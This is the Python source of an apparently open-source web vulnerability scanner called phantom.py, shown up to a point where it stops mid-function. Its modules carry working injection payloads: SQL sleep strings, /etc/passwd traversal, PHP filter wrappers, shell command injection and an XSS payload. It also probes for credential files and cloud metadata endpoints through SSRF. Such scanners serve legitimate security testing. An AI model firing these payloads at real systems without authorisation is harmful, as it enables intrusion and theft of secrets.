#!/usr/bin/env python3
"""
phantom.py — autonomous web vulnerability discovery, exploitation and reporting.

One file. Feed it a target. It reconnoiters, discovers content, hunts
vulnerability classes, and writes the report. MIT licensed.
"""
import argparse
import asyncio
import hashlib
import html
import json
import os
import random
import re
import socket
import string
import sys
import time
import urllib.parse
from collections import defaultdict
from datetime import datetime

import httpx
from bs4 import BeautifulSoup

__version__ = "0.2.0"

UA = ("Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) "
      "AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")
DEFAULT_THREADS = 30
DEFAULT_TIMEOUT = 12

SENSITIVE_PATHS = [
    "/.git/HEAD", "/.git/config", "/.env", "/.env.bak", "/.env.local",
    "/.aws/credentials", "/.svn/entries", "/.DS_Store", "/backup.zip",
    "/backup.tar.gz", "/db.sql", "/dump.sql", "/database.sql",
    "/admin", "/admin/", "/administrator", "/wp-admin", "/login", "/signin",
    "/api", "/api/", "/graphql", "/phpinfo.php", "/server-status",
    "/.well-known/security.txt", "/robots.txt", "/sitemap.xml",
    "/.htaccess", "/web.config", "/WEB-INF/web.xml", "/actuator",
    "/actuator/heapdump", "/debug/vars", "/metrics",
    "/swagger", "/swagger.json", "/openapi.json", "/api-docs",
    "/phpmyadmin", "/manager/html", "/solr", "/jenkins", "/kibana",
    "/grafana", "/package.json", "/composer.json", "/Dockerfile",
    "/docker-compose.yml", "/id_rsa", "/.ssh/id_rsa",
]

DIRB_WORDLIST = [
    "admin", "administrator", "api", "app", "assets", "backup", "backups",
    "beta", "blog", "cgi-bin", "config", "configuration", "console",
    "content", "css", "dashboard", "data", "db", "debug", "dev",
    "development", "docs", "documentation", "download", "downloads",
    "editor", "email", "env", ".env", "files", "forum", "ftp", "gateway",
    "git", ".git", "grafana", "graphql", "help", "home", "images", "img",
    "index", "install", "installer", "internal", "intranet", "jenkins",
    "js", "json", "kibana", "legacy", "lib", "library", "links", "login",
    "logout", "mail", "manager", "media", "member", "members", "metrics",
    "mobile", "modules", "monitor", "monitoring", "mysql", "new", "news",
    "old", "panel", "phpinfo", "phpmyadmin", "pma", "portal", "private",
    "prod", "production", "public", "register", "release", "reports",
    "resources", "rest", "robots.txt", "rss", "sandbox", "search",
    "secret", "secure", "server", "server-status", "service", "services",
    "settings", "setup", "share", "shared", "shop", "site", "sitemap.xml",
    "solr", "source", "sso", "staff", "static", "status", "storage",
    "staging", "sub", "support", "swagger", "swagger.json", "system",
    "temp", "template", "templates", "test", "testing", "tests", "theme",
    "themes", "tmp", "tools", "uploads", "upload", "user", "users",
    "util", "utils", "v1", "v2", "v3", "vendor", "version", "web",
    "webapp", "webmail", "webroot", "wp-admin", "wp-content",
    "wp-includes", "wp-login.php", "wp-json", "xmlrpc.php",
]

PARAM_NAMES = [
    "id", "page", "cat", "category", "file", "path", "url", "next",
    "redirect", "return", "returnTo", "returnUrl", "q", "search", "query",
    "s", "keyword", "name", "user", "param", "data", "src", "source",
    "ref", "reference", "continue", "target", "dest", "destination",
    "go", "goto", "link", "rurl", "template", "preview", "include",
    "inc", "module", "mod", "action", "cmd", "exec", "command", "host",
    "server", "site", "domain", "lang", "locale", "theme", "view",
    "type", "sort", "order", "filter", "status", "state", "token", "key",
]

TECH_SIGNATURES = {
    "wordpress": ["wp-content", "wp-includes", "wp-json"],
    "drupal": ["drupal", "sites/default", "drupal.js"],
    "joomla": ["joomla", "/media/jui/", "com_content"],
    "laravel": ["laravel_session", "XSRF-TOKEN", "illuminate"],
    "django": ["csrfmiddlewaretoken", "__django"],
    "express": ["x-powered-by: express", "connect.sid"],
    "php": ["phpsessid", ".php"],
    "asp.net": ["asp.net", "aspx", "asp.net_sessionid"],
    "java": ["jsessionid", "jsessionid="],
    "nginx": ["nginx"],
    "apache": ["apache"],
    "iis": ["microsoft-iis", "x-aspnet"],
    "cloudflare": ["cloudflare", "__cfduid", "__cf_bm"],
    "react": ["__next_data__", "react", "_reactroot"],
    "vue": ["data-v-", "vue"],
    "angular": ["ng-version", "ng-app"],
    "next.js": ["__next_data__"],
    "nuxt": ["__nuxt__"],
    "svelte": ["svelte"],
    "rails": ["rails", "csrf-param", "_session_id"],
    "spring": ["spring", "jsessionid"],
    "flask": ["flask", "werkzeug"],
    "fastapi": ["fastapi", "openapi.json"],
}


def log(msg, level="*"):
    ts = datetime.now().strftime("%H:%M:%S")
    colors = {"*": "\033[0m", "+": "\033[92m", "-": "\033[91m",
              "!": "\033[93m", "I": "\033[94m"}
    color = colors.get(level, "")
    print(f"[{ts}] [{color}{level}\033[0m] {msg}", flush=True)


def rand_str(n=8):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=n))


def normalize_url(base, path):
    if not base.startswith("http"):
        base = "https://" + base
    return urllib.parse.urljoin(base.rstrip("/") + "/", path.lstrip("/"))


def get_base_url(target):
    if not target.startswith("http"):
        target = "https://" + target
    p = urllib.parse.urlparse(target)
    return f"{p.scheme}://{p.netloc}"


def get_host(base_url):
    return urllib.parse.urlparse(base_url).netloc.split(":")[0]


def sha1(data):
    if isinstance(data, str):
        data = data.encode("utf-8", errors="replace")
    return hashlib.sha1(data).hexdigest()


# ─── HTTP CLIENT ─────────────────────────────────────────────────────────────
class HttpClient:
    def __init__(self, base_url, timeout=DEFAULT_TIMEOUT, threads=DEFAULT_THREADS,
                 follow_redirects=False, proxy=None):
        self.base_url = base_url
        self.timeout = timeout
        self.threads = threads
        self.follow_redirects = follow_redirects
        self.proxy = proxy
        self.client = None

    async def __aenter__(self):
        self.client = httpx.AsyncClient(
            timeout=self.timeout,
            follow_redirects=self.follow_redirects,
            verify=False,
            proxy=self.proxy,
            headers={"User-Agent": UA, "Accept": "*/*",
                     "Accept-Language": "en-US,en;q=0.9"},
        )
        if getattr(self, "extra_headers", None):
            self.client.headers.update(self.extra_headers)
        if getattr(self, "cookie", None):
            self.client.headers["Cookie"] = self.cookie
        return self

    async def __aexit__(self, *a):
        await self.client.aclose()

    def _url(self, path):
        if path.startswith("http://") or path.startswith("https://"):
            return path
        return normalize_url(self.base_url, path)

    async def get(self, path, **kw):
        try:
            return await self.client.get(self._url(path), **kw)
        except Exception:
            return None

    async def post(self, path, **kw):
        try:
            return await self.client.post(self._url(path), **kw)
        except Exception:
            return None

    async def request(self, method, path, **kw):
        try:
            return await self.client.request(method, self._url(path), **kw)
        except Exception:
            return None


# ─── FINDINGS STORE ──────────────────────────────────────────────────────────
class Findings:
    def __init__(self):
        self.items = []
        self._seen = set()

    def add(self, severity, vuln_class, url, evidence, description, request="", response=""):
        key = (vuln_class, url, sha1(evidence)[:16])
        if key in self._seen:
            return
        self._seen.add(key)
        self.items.append({
            "severity": severity,
            "class": vuln_class,
            "url": url,
            "evidence": evidence[:500],
            "description": description,
            "request": request[:1000],
            "response": response[:1000],
            "timestamp": datetime.now().isoformat(),
        })
        log(f"  [{severity.upper()}] {vuln_class} — {url}", "+")

    def by_severity(self):
        order = {"critical": 0, "high": 1, "medium": 2, "low": 3, "info": 4}
        return sorted(self.items, key=lambda x: (order.get(x["severity"], 9), x["class"]))

    def count(self, severity):
        return sum(1 for i in self.items if i["severity"] == severity)


# ─── RECON MODULE ────────────────────────────────────────────────────────────
class Recon:
    def __init__(self, http, findings):
        self.http = http
        self.findings = findings
        self.subdomains = set()
        self.technologies = defaultdict(list)
        self.interesting = []
        self.forms = []
        self.links = set()
        self.index_response = None

    async def run(self):
        log("[recon] starting")
        await self.fingerprint()
        await self.check_sensitive_paths()
        await self.parse_robots()
        await self.parse_index()
        await self.crtsh_subdomains()
        log(f"[recon] done — {len(self.interesting)} interesting items, "
            f"{len(self.technologies)} tech signatures", "I")
        return self

    async def fingerprint(self):
        r = await self.http.get("/")
        self.index_response = r
        if not r:
            log(f"[recon] could not reach {self.http.base_url}", "-")
            return
        headers_str = str(dict(r.headers)).lower()
        body = r.text
        body_lower = body.lower()
        for tech, needles in TECH_SIGNATURES.items():
            if any(n.lower() in body_lower or n.lower() in headers_str for n in needles):
                self.technologies[tech].append("body/header sig")
        server = r.headers.get("server", "")
        if server:
            self.technologies["server"].append(server)
        powered = r.headers.get("x-powered-by", "")
        if powered:
            self.technologies["x-powered-by"].append(powered)
        if r.status_code in (301, 302, 307, 308):
            self.interesting.append(f"root redirect → {r.headers.get('location', '?')}")

    async def check_sensitive_paths(self):
        log("[recon] probing sensitive paths")
        sem = asyncio.Semaphore(self.http.threads)

        async def probe(path):
            async with sem:
                r = await self.http.get(path)
                if not r:
                    return
                if r.status_code in (200, 401, 403):
                    snippet = r.text[:200].replace("\n", " ").strip()
                    self.interesting.append(f"{r.status_code} {path} — {snippet}")
                    log(f"  [{r.status_code}] {path}", "+")
                    if r.status_code == 200 and len(r.text) > 0:
                        self.findings.add("info", "exposed_file", self.http.base_url + path,
                                          snippet, f"Path returns 200: {path}")

        await asyncio.gather(*[probe(p) for p in SENSITIVE_PATHS])

    async def parse_robots(self):
        r = await self.http.get("/robots.txt")
        if not r or r.status_code != 200:
            return
        for line in r.text.splitlines():
            if line.lower().startswith("disallow:"):
                p = line.split(":", 1)[1].strip()
                if p and p != "/":
                    self.interesting.append(f"robots.txt disallow: {p}")

    async def parse_index(self):
        if not self.index_response or self.index_response.status_code != 200:
            return
        soup = BeautifulSoup(self.index_response.text, "html.parser")
        for form in soup.find_all("form"):
            action = form.get("action", "")
            method = form.get("method", "get").lower()
            inputs = [{"name": i.get("name"), "type": i.get("type", "text")}
                      for i in form.find_all("input")]
            self.forms.append({"action": action, "method": method, "inputs": inputs})
        for a in soup.find_all("a", href=True):
            href = a["href"]
            if href.startswith("/") and not href.startswith("//"):
                self.links.add(href)
            elif href.startswith("http"):
                parsed = urllib.parse.urlparse(href)
                if parsed.netloc == get_host(self.http.base_url):
                    self.links.add(parsed.path + ("?" + parsed.query if parsed.query else ""))

    async def crtsh_subdomains(self):
        host = get_host(self.http.base_url)
        # Skip for localhost / IPs / single-label hosts
        if (host in ("localhost", "127.0.0.1", "0.0.0.0")
                or host.replace(".", "").isdigit()
                or "." not in host):
            return
        parts = host.split(".")
        if len(parts) < 2:
            return
        base_domain = ".".join(parts[-2:])
        log(f"[recon] crt.sh subdomain enum for {base_domain}")
        try:
            async with httpx.AsyncClient(timeout=15, verify=False) as c:
                r = await c.get(f"https://crt.sh/?q=%.{base_domain}&output=json")
                if r.status_code == 200:
                    for entry in r.json():
                        for name in entry.get("name_value", "").split("\n"):
                            name = name.strip().lstrip("*.")
                            if name and name != base_domain and base_domain in name:
                                self.subdomains.add(name)
        except Exception:
            pass
        if self.subdomains:
            log(f"[recon] found {len(self.subdomains)} subdomains", "+")


# ─── CONTENT DISCOVERY (FP-killing dirb) ────────────────────────────────────
class ContentDiscovery:
    def __init__(self, http, findings, wordlist=None):
        self.http = http
        self.findings = findings
        self.wordlist = wordlist or DIRB_WORDLIST
        self.baseline_status = None
        self.baseline_len = None
        self.baseline_hash = None
        self.discovered = []

    async def _baseline(self):
        path = "/" + rand_str(12) + ".html"
        r = await self.http.get(path)
        if r:
            self.baseline_status = r.status_code
            self.baseline_len = len(r.text)
            self.baseline_hash = sha1(r.text)
            log(f"[dirb] baseline: {r.status_code} / len={self.baseline_len}")

    async def run(self):
        log(f"[dirb] content discovery — {len(self.wordlist)} paths")
        await self._baseline()
        sem = asyncio.Semaphore(self.http.threads)

        async def probe(word):
            async with sem:
                path = "/" + word
                r = await self.http.get(path)
                if not r:
                    return
                # FP kill: identical to 404 baseline
                if (r.status_code == self.baseline_status
                        and len(r.text) == self.baseline_len
                        and sha1(r.text) == self.baseline_hash):
                    return
                if r.status_code in (200, 401, 403, 500):
                    snippet = r.text[:150].replace("\n", " ").strip()
                    self.discovered.append({"path": path, "status": r.status_code,
                                            "len": len(r.text), "snippet": snippet})
                    log(f"  [{r.status_code}] {path} ({len(r.text)}b)", "+")

        await asyncio.gather(*[probe(w) for w in self.wordlist])
        log(f"[dirb] done — {len(self.discovered)} paths found", "I")
        return self.discovered


# ─── VULN MODULES ────────────────────────────────────────────────────────────
class SQLiModule:
    """Error-based + time-based + boolean-based SQLi detection."""
    def __init__(self, http, findings):
        self.http = http
        self.findings = findings

    def _has_sql_error(self, body):
        sigs = [
            r"you have an error in your sql syntax",
            r"warning: mysql",
            r"unclosed quotation mark after the character string",
            r"quoted string not properly terminated",
            r"pg_query\(\)",
            r"postgresql.*error",
            r"warning: pg_",
            r"npgsql\.",
            r"pg::syntaxerror",
            r"ora-\d{5}",
            r"sqlite3::",
            r"sqlite\.exception",
            r"unrecognized token",
            r"sqlstate\[",
            r"\bsql error\b",
            r"mysql_fetch",
            r"mysql_num_rows",
            r"odbc.*driver",
            r"db2 sql error",
            r"sybase message",
            r"microsoft sql server",
            r"microsoft ole db provider for sql server",
            r"native client",
        ]
        body_lower = body.lower()
        return any(re.search(s, body_lower) for s in sigs)

    def _extract_error(self, body):
        for line in body.splitlines():
            if any(k in line.lower() for k in ["error", "warning", "sql", "syntax", "token"]):
                return line.strip()[:300]
        return body[:300]

    def _replace_param(self, url, name, value):
        parsed = urllib.parse.urlparse(url)
        params = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
        new_params = [(n, value if n == name else v) for n, v in params]
        return urllib.parse.urlunparse(parsed._replace(
            query=urllib.parse.urlencode(new_params)))

    ERROR_SIGNATURES = [
        r"you have an error in your sql syntax",
        r"warning: mysql",
        r"unclosed quotation mark after the character string",
        r"quoted string not properly terminated",
        r"pg_query\(\)",
        r"postgresql.*ERROR",
        r"warning: pg_",
        r"valid PostgreSQL result",
        r"Npgsql\.",
        r"PG::SyntaxError",
        r"ORA-\d{5}",
        r"Oracle error",
        r"SQLite/JDBCDriver",
        r"SQLite\.Exception",
        r"System\.Data\.SQLite\.SQLiteException",
        r"Warning: sqlite_",
        r"SQL syntax.*?MySQL",
        r"Warning: mysql_",
        r"com\.mysql\.jdbc",
        r"SQLite3::",
        r"SQLSTATE\[",
        r"native client",
        r"ODBC.*Driver",
        r"DB2 SQL error",
        r"Sybase message",
        r"Sybase.*Server message",
        r"Microsoft SQL Server",
        r"Microsoft OLE DB Provider for SQL Server",
        r"\bSQL error\b",
    ]

    async def run(self, urls):
        log(f"[sqli] testing {len(urls)} URLs")
        sem = asyncio.Semaphore(self.http.threads)

        async def test(url):
            async with sem:
                await self._test_url(url)
        await asyncio.gather(*[test(u) for u in urls])

    async def _test_url(self, url):
        parsed = urllib.parse.urlparse(url)
        if not parsed.query:
            return
        params = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
        for name, original in params:
            # 1. Error-based: inject a single quote
            payload = original + "'"
            test_url = self._replace_param(url, name, payload)
            r = await self.http.get(test_url)
            if r and self._has_sql_error(r.text):
                self.findings.add("high", "sqli_error", test_url,
                                  self._extract_error(r.text),
                                  f"Parameter '{name}' triggers SQL error on quote injection")
                continue

            # 2. Time-based: SLEEP(5) / pg_sleep / WAITFOR DELAY
            for db, payload in [
                ("mysql", "' AND SLEEP(5)-- -"),
                ("mysql", "' OR SLEEP(5)-- -"),
                ("postgres", "'; SELECT pg_sleep(5)--"),
                ("mssql", "'; WAITFOR DELAY '0:0:5'--"),
                ("sqlite", "' AND 1=LIKE('ABCDEFG', UPPER(HEX(RANDOMBLOB(500000000/2))))--"),
            ]:
                test_url = self._replace_param(url, name, payload)
                start = time.time()
                r = await self.http.get(test_url)
                elapsed = time.time() - start
                if r and elapsed > 4.5:
                    self.findings.add("critical", "sqli_time", test_url,
                                      f"{db} payload delayed response by {elapsed:.1f}s",
                                      f"Parameter '{name}' — {db} time-based blind SQLi")
                    break

            # 3. Boolean-based: compare two responses
            true_payload = original + " AND 1=1"
            false_payload = original + " AND 1=2"
            r_true = await self.http.get(self._replace_param(url, name, true_payload))
            r_false = await self.http.get(self._replace_param(url, name, false_payload))
            if r_true and r_false:
                len_true = len(r_true.text)
                len_false = len(r_false.text)
                # Only flag when both succeed AND the response bodies differ meaningfully
                if (r_true.status_code == 200 and r_false.status_code == 200
                        and abs(len_true - len_false) > 30):
                    self.findings.add("high", "sqli_boolean", test_url,
                                      f"1=1 len={len_true}, 1=2 len={len_false}",
                                      f"Parameter '{name}' — boolean-based SQLi (response diff)")


class LFIModule:
    """Local File Inclusion / path traversal."""
    def __init__(self, http, findings):
        self.http = http
        self.findings = findings

    TRAVERSAL_PAYLOADS = [
        "../../../../etc/passwd",
        "..%2f..%2f..%2f..%2fetc%2fpasswd",
        "....//....//....//....//etc/passwd",
        "..\/..\/..\/..\/etc/passwd",
        "%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
        "%252e%252e%252f%252e%252e%252fetc%252fpasswd",
        "....\\\\....\\\\....\\\\etc\\\\passwd",
        "/etc/passwd",
    ]

    LINUX_HINTS = ["root:x:", "root:*:", "root:!", "daemon:", "bin:", "sys:", "nobody:"]
    PHP_WRAPPERS = [
        "php://filter/convert.base64-encode/resource=index",
        "php://filter/convert.base64-encode/resource=../etc/passwd",
        "php://filter/read=convert.base64-encode/resource=/etc/passwd",
    ]

    async def run(self, urls):
        log(f"[lfi] testing {len(urls)} URLs")
        sem = asyncio.Semaphore(self.http.threads)

        async def test(url):
            async with sem:
                await self._test_url(url)
        await asyncio.gather(*[test(u) for u in urls])

    async def _test_url(self, url):
        parsed = urllib.parse.urlparse(url)
        if not parsed.query:
            return
        params = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
        for name, original in params:
            for payload in self.TRAVERSAL_PAYLOADS:
                test_url = self._replace_param(url, name, payload)
                r = await self.http.get(test_url)
                if r and self._looks_like_passwd(r.text):
                    self.findings.add("critical", "lfi", test_url,
                                      self._extract_passwd(r.text),
                                      f"Parameter '{name}' — LFI reads /etc/passwd via {payload}")
                    break
            for wrapper in self.PHP_WRAPPERS:
                test_url = self._replace_param(url, name, wrapper)
                r = await self.http.get(test_url)
                if r and self._looks_like_base64_php(r.text):
                    self.findings.add("high", "lfi_php_wrapper", test_url,
                                      r.text[:300],
                                      f"Parameter '{name}' — PHP wrapper leaks source")
                    break

    def _looks_like_passwd(self, body):
        return any(h in body for h in self.LINUX_HINTS) and ":" in body and "\n" in body

    def _looks_like_base64_php(self, body):
        if len(body) < 50:
            return False
        try:
            import base64
            decoded = base64.b64decode(body.strip(), validate=True)
            return b"<?php" in decoded or b"<?=" in decoded
        except Exception:
            return False

    def _extract_passwd(self, body):
        for line in body.splitlines():
            if "root:" in line:
                return line[:200]
        return body[:200]

    def _replace_param(self, url, name, value):
        parsed = urllib.parse.urlparse(url)
        params = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
        new_params = [(n, value if n == name else v) for n, v in params]
        return urllib.parse.urlunparse(parsed._replace(
            query=urllib.parse.urlencode(new_params)))


class CmdIModule:
    """Command injection via sleep-based detection."""
    def __init__(self, http, findings):
        self.http = http
        self.findings = findings

    PAYLOADS = [
        ("sleep 5", 4.5),
        ("; sleep 5", 4.5),
        ("| sleep 5", 4.5),
        ("&& sleep 5", 4.5),
        ("`sleep 5`", 4.5),
        ("$(sleep 5)", 4.5),
        ("| ping -c 5 127.0.0.1", 4.5),
        ("&& ping -c 5 127.0.0.5", 4.5),
        ("| timeout 5", 4.5),
        ("&& timeout 5", 4.5),
    ]

    async def run(self, urls):
        log(f"[cmdi] testing {len(urls)} URLs")
        sem = asyncio.Semaphore(self.http.threads)

        async def test(url):
            async with sem:
                await self._test_url(url)
        await asyncio.gather(*[test(u) for u in urls])

    async def _test_url(self, url):
        parsed = urllib.parse.urlparse(url)
        if not parsed.query:
            return
        params = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
        for name, original in params:
            # Error-based: inject a command that produces shell output/error
            error_payloads = [
                ("`id`", ["uid=", "gid="]),
                ("$(id)", ["uid=", "gid="]),
                ("; id", ["uid=", "gid="]),
                ("| id", ["uid=", "gid="]),
                ("`cat /etc/hostname`", []),
                ("$(cat /etc/hostname)", []),
            ]
            for payload, markers in error_payloads:
                test_url = self._replace_param(url, name, payload)
                r = await self.http.get(test_url)
                if not r:
                    continue
                if any(m in r.text for m in markers):
                    self.findings.add("critical", "cmdi", test_url,
                                      r.text[:300],
                                      f"Parameter '{name}' — command injection (output of 'id' in response)")
                    break
            # Time-based
            for payload, threshold in self.PAYLOADS:
                test_url = self._replace_param(url, name, payload)
                start = time.time()
                r = await self.http.get(test_url)
                elapsed = time.time() - start
                if r and elapsed > threshold:
                    self.findings.add("critical", "cmdi_time", test_url,
                                      f"Response delayed {elapsed:.1f}s by '{payload}'",
                                      f"Parameter '{name}' — command injection (time-based)")
                    break

    def _replace_param(self, url, name, value):
        parsed = urllib.parse.urlparse(url)
        params = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
        new_params = [(n, value if n == name else v) for n, v in params]
        return urllib.parse.urlunparse(parsed._replace(
            query=urllib.parse.urlencode(new_params)))




class XSSModule:
    """Reflected XSS detection via unique canary."""

    def __init__(self, http, findings):
        self.http = http
        self.findings = findings

    async def run(self, urls):
        log(f"[xss] testing {len(urls)} URLs")
        sem = asyncio.Semaphore(self.http.threads)

        async def test(url):
            async with sem:
                await self._test_url(url)
        await asyncio.gather(*[test(u) for u in urls])

    async def _test_url(self, url):
        parsed = urllib.parse.urlparse(url)
        if not parsed.query:
            return
        params = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
        for name, original in params:
            canary = "p" + rand_str(10) + "x"
            payload = f"<svg/onload=alert('{canary}')>"
            test_url = self._replace_param(url, name, payload)
            r = await self.http.get(test_url)
            if not r:
                continue
            if canary in r.text:
                self.findings.add("high", "xss_reflected", test_url,
                                  f"canary '{canary}' reflected unescaped",
                                  f"Parameter '{name}' — reflected XSS")
            else:
                if canary in html.unescape(r.text):
                    self.findings.add("low", "xss_encoded", test_url,
                                      "canary reflected but HTML-encoded",
                                      f"Parameter '{name}' — encoded reflection")

    def _replace_param(self, url, name, value):
        parsed = urllib.parse.urlparse(url)
        params = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
        new_params = [(n, value if n == name else v) for n, v in params]
        return urllib.parse.urlunparse(parsed._replace(
            query=urllib.parse.urlencode(new_params)))


class OpenRedirectModule:
    """Open redirect detection via external canary domain."""

    CANARY = "phantom-canary.example.com"

    def __init__(self, http, findings):
        self.http = http
        self.findings = findings

    async def run(self, urls):
        log(f"[redirect] testing {len(urls)} URLs")
        sem = asyncio.Semaphore(self.http.threads)

        async def test(url):
            async with sem:
                await self._test_url(url)
        await asyncio.gather(*[test(u) for u in urls])

    async def _test_url(self, url):
        redirect_params = ["url", "next", "redirect", "return", "returnto",
                           "returnurl", "rurl", "target", "dest", "destination",
                           "go", "goto", "link", "continue", "return_to"]
        parsed = urllib.parse.urlparse(url)
        params = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
        for name, original in params:
            if name.lower() in redirect_params:
                payload = f"https://{self.CANARY}"
                test_url = self._replace_param(url, name, payload)
                r = await self.http.get(test_url, follow_redirects=False)
                if r and r.status_code in (301, 302, 307, 308):
                    loc = r.headers.get("location", "")
                    if self.CANARY in loc:
                        self.findings.add("medium", "open_redirect", test_url,
                                          f"redirects to {loc}",
                                          f"Parameter '{name}' — open redirect")

    def _replace_param(self, url, name, value):
        parsed = urllib.parse.urlparse(url)
        params = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
        new_params = [(n, value if n == name else v) for n, v in params]
        return urllib.parse.urlunparse(parsed._replace(
            query=urllib.parse.urlencode(new_params)))


class SSRFModule:
    """SSRF detection via internal host probing."""

    def __init__(self, http, findings):
        self.http = http
        self.findings = findings

    INTERNAL_TARGETS = [
        "http://169.254.169.254/latest/meta-data/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://127.0.0.1:80/",
        "http://127.0.0.1:8080/",
        "http://127.0.0.1:8000/",
        "http://127.0.0.1:3306/",
        "http://127.0.0.1:5432/",
        "http://127.0.0.1:6379/",
    ]

    async def run(self, urls):
        log(f"[ssrf] testing {len(urls)} URLs")
        sem = asyncio.Semaphore(self.http.threads)

        async def test(url):
            async with sem:
                await self._test_url(url)
        await asyncio.gather(*[test(u) for u in urls])

    async def _test_url(self, url):
        parsed = urllib.parse.urlparse(url)
        if not parsed.query:
            return
        params = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
        for name, original in params:
            confirmed_targets = []
            for target in self.INTERNAL_TARGETS:
                test_url = self._replace_param(url, name, target)
                r = await self.http.get(test_url)
                if not r:
                    continue
                body = r.text
                if "ami-id" in body or "instance-id" in body:
                    self.findings.add("critical", "ssrf_aws_metadata", test_url,
                                      body[:300],
                                      f"Parameter '{name}' — SSRF reads AWS metadata")
                    break
                if "machineType" in body:
                    self.findings.add("critical", "ssrf_gcp_metadata", test_url,
                                      body[:300],
                                      f"Parameter '{name}' — SSRF reads GCP metadata")
                    break
                has_fetch_evidence = False
                if "ami-id" in body or "machineType" in body:
                    has_fetch_evidence = True
                elif "<pre>" in body and "</pre>" in body:
                    inner = body.split("<pre>", 1)[1].split("</pre>", 1)[0].strip()
                    if inner:
                        has_fetch_evidence = True
                fetched_ok = (r.status_code == 200 and target in body
                              and has_fetch_evidence)
                tried_and_failed = (r.status_code == 500
                                    and ("urlopen error" in body
                                         or "Connection refused" in body
                                         or "fetch failed" in body.lower()
                                         or "timed out" in body.lower()))
                if fetched_ok or tried_and_failed:
                    confirmed_targets.append((target, test_url, body))
            # One finding per param per URL — list all confirmed targets
            if confirmed_targets:
                targets_list = ", ".join(t for t, _, _ in confirmed_targets[:5])
                first_url = confirmed_targets[0][1]
                first_body = confirmed_targets[0][2]
                self.findings.add("medium", "ssrf_internal", first_url,
                                  first_body[:200],
                                  f"Parameter '{name}' — SSRF confirmed on {len(confirmed_targets)} internal targets: {targets_list}")

    def _replace_param(self, url, name, value):
        parsed = urllib.parse.urlparse(url)
        params = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
        new_params = [(n, value if n == name else v) for n, v in params]
        return urllib.parse.urlunparse(parsed._replace(
            query=urllib.parse.urlencode(new_params)))


# ─── PARAM MINER ─────────────────────────────────────────────────────────────
class ParamMiner:
    """Discovers hidden GET parameters by response-diffing."""
    def __init__(self, http, findings):
        self.http = http
        self.findings = findings
        self.discovered_params = defaultdict(list)

    async def run(self, urls):
        log(f"[params] mining hidden params on {len(urls)} URLs")
        for url in urls[:20]:
            await self._mine_url(url)
        log(f"[params] done — {sum(len(v) for v in self.discovered_params.values())} params found", "I")

    async def _mine_url(self, url):
        parsed = urllib.parse.urlparse(url)
        base = urllib.parse.urlunparse(parsed._replace(query=""))
        r_base = await self.http.get(base)
        if not r_base:
            return
        base_len = len(r_base.text)
        base_hash = sha1(r_base.text)
        sem = asyncio.Semaphore(self.http.threads)

        async def probe(param):
            probe_url = f"{base}?{param}=phantom_canary_{rand_str(6)}"
            r = await self.http.get(probe_url)
            if not r:
                return
            if len(r.text) != base_len or sha1(r.text) != base_hash:
                self.discovered_params[url].append(param)
                log(f"  [param] {param} changes response on {base}", "+")

        await asyncio.gather(*[probe(p) for p in PARAM_NAMES])

    def get_params_for(self, url):
        return self.discovered_params.get(url, [])


# ─── CRAWLER ─────────────────────────────────────────────────────────────────
class Crawler:
    def __test__(self, http, findings):
        self.http = http
        self.findings = findings
        self.visited = set()
        self.urls_with_params = set()
        self.forms = []
        self.max_pages = 50

    def __init__(self, http, findings, max_pages=50):
        self.http = http
        self.findings = findings
        self.visited = __visited = set()
        self.urls_with_params = set()
        self.forms = []
        self.max_pages = max_pages

    async def run(self):
        log(f"[crawl] crawling up to {self.max_pages} pages")
        queue = ["/"]
        while queue and len(self.visited) < self.max_pages:
            batch = queue[:20]
            queue = queue[20:]
            results = await asyncio.gather(*[self._fetch(u) for u in batch])
            for url, r in results:
                if not r:
                    continue
                self.visited.add(url)
                if "?" in url:
                    self.urls_with_params.add(url)
                soup = BeautifulSoup(r.text, "html.parser")
                for a in soup.find_all("a", href=True):
                    href = a["href"]
                    if href.startswith("/") and not href.startswith("//"):
                        if href not in self.visited and href not in queue:
                            queue.append(href)
                    elif href.startswith("http"):
                        parsed = urllib.parse.urlparse(href)
                        if parsed.netloc == get_host(self.http.base_url):
                            path_q = parsed.path + ("?" + parsed.query if parsed.query else "")
                            if path_q not in self.visited and path_q not in queue:
                                queue.append(path_q)
                for form in soup.find_all("form"):
                    action = form.get("action", "")
                    method = form.get("method", "get").lower()
                    inputs = [{"name": i.get("name"), "type": i.get("type", "text")}
                              for i in form.find_all("input")]
                    self.forms.append({"action": action, "method": method, "inputs": inputs})
        log(f"[crawl] done — {len(self.visited)} pages, "
            f"{len(self.urls_with_params)} with params, {len(self.forms)} forms", "I")
        return self

    async def _fetch(self, path):
        r = await self.http.get(path)
        return (path, r)


# ─── REPORT ──────────────────────────────────────────────────────────────────
class Report:
    def __init__(self, findings, recon, crawler, dirb, params):
        self.findings = findings
        self.recon = recon
        self.crawler = crawler
        self.dirb = dirb
        self.params = params

    def markdown(self):
        now = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        lines = [
            f"# Phantom Report — {self.recon.http.base_url}",
            f"**Generated:** {now}",
            f"**Findings:** {len(self.findings.items)} "
            f"(C:{self.findings.count('critical')} H:{self.findings.count('high')} "
            f"M:{self.findings.count('medium')} L:{self.findings.count('low')} I:{self.findings.count('info')})",
            "",
            "## Technologies",
        ]
        for tech, evidences in self.recon.technologies.items():
            lines.append(f"- **{tech}**: {', '.join(evidences)}")
        lines.append("")
        lines.append("## Subdomains")
        for s in sorted(self.recon.subdomains):
            lines.append(f"- {s}")
        lines.append("")
        lines.append("## Interesting Paths")
        for i in self.recon.interesting:
            lines.append(f"- {i}")
        lines.append("")
        lines.append("## Discovered Paths (dirb)")
        for d in self.dirb or []:
